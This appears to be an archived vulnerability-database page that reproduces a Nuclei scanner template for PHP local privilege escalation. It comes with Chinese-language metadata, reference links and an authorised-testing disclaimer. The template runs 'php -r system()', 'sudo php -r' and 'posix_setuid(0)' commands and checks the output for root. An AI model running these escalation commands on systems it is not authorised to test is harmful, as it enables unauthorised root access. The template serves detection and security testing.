---
title: 'privesc-php: PHP - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: php
product: php
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-php.yaml
biupoc_url: https://poc.biu.life/ti/eKRP3HctQDhjHe_EwVFp8Z_Dm_nIQI48jpHEDgUFVgfEMH9ufO66B6simEprSJ3CyETr2tJapaADcVhAeoY
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2024/CVE-2024-XXXX/privesc-php.yaml
- https://www.exploit-db.com/exploits/37819
- https://medium.com/@rebaleos0/privilege-escalation-all-all-nopasswd-usr-bin-php-241a2c43e58d
- https://www.sentinelone.com/vulnerability-database/cve-2021-21703/
- https://bugs.php.net/bug.php?id=81026
- https://github.com/composer/composer/security/advisories/GHSA-7c6p-848j-wh5h
- https://research.splunk.com/endpoint/4fc4c031-e5be-4cc0-8cf9-49f9f507bcb5/
- https://www.tenable.com/plugins/was/113039
- https://jakgibb.github.io/nagiosxi-root-rce-exploit/
- https://lwn.net/Vulnerabilities/597468/
---

# privesc-php: PHP - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eKRP3HctQDhjHe_EwVFp8Z_Dm_nIQI48jpHEDgUFVgfEMH9ufO66B6simEprSJ3CyETr2tJapaADcVhAeoY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：php
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PHP is a popular server-side scripting language that is widely used for web development. It is known for its ease of use, flexibility, and broad support for web frameworks and content management systems. PHP is commonly used to create dynamic web pages, process form data, manage sessions, and interact with databases.

## PoC

```yaml
id: privesc-php

info:
  name: PHP - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    PHP is a popular server-side scripting language that is widely used for web development. It is known for its ease of use, flexibility, and broad support for web frameworks and content management systems. PHP is commonly used to create dynamic web pages, process form data, manage sessions, and interact with databases.
  reference:
    - https://gtfobins.github.io/gtfobins/php/
  metadata:
    verified: true
    max-request: 4
  tags: code,linux,php,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      php -r 'system("whoami");'

  - engine:
      - sh
      - bash
    source: |
      sudo php -r 'system("whoami");'

  - engine:
      - sh
      - bash
    source: |
      php -r "posix_setuid(0); system("whoami");"

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
          - 'contains(code_4_response, "root")'
        condition: or
# digest: 490a004630440220718e9daab27236b0aa107e0c48df0aa520b324de599ddee266f9f3512c33c8e302205621f323fa251586f6e7db2c10ff0fa7b851274ab799829a2901213824c26e04:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-php-php-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-php-php-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-php.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2024/CVE-2024-XXXX/privesc-php.yaml
- https://www.exploit-db.com/exploits/37819
- https://medium.com/@rebaleos0/privilege-escalation-all-all-nopasswd-usr-bin-php-241a2c43e58d
- https://www.sentinelone.com/vulnerability-database/cve-2021-21703/
- https://bugs.php.net/bug.php?id=81026
- https://github.com/composer/composer/security/advisories/GHSA-7c6p-848j-wh5h
- https://research.splunk.com/endpoint/4fc4c031-e5be-4cc0-8cf9-49f9f507bcb5/
- https://www.tenable.com/plugins/was/113039
- https://jakgibb.github.io/nagiosxi-root-rce-exploit/
- https://lwn.net/Vulnerabilities/597468/
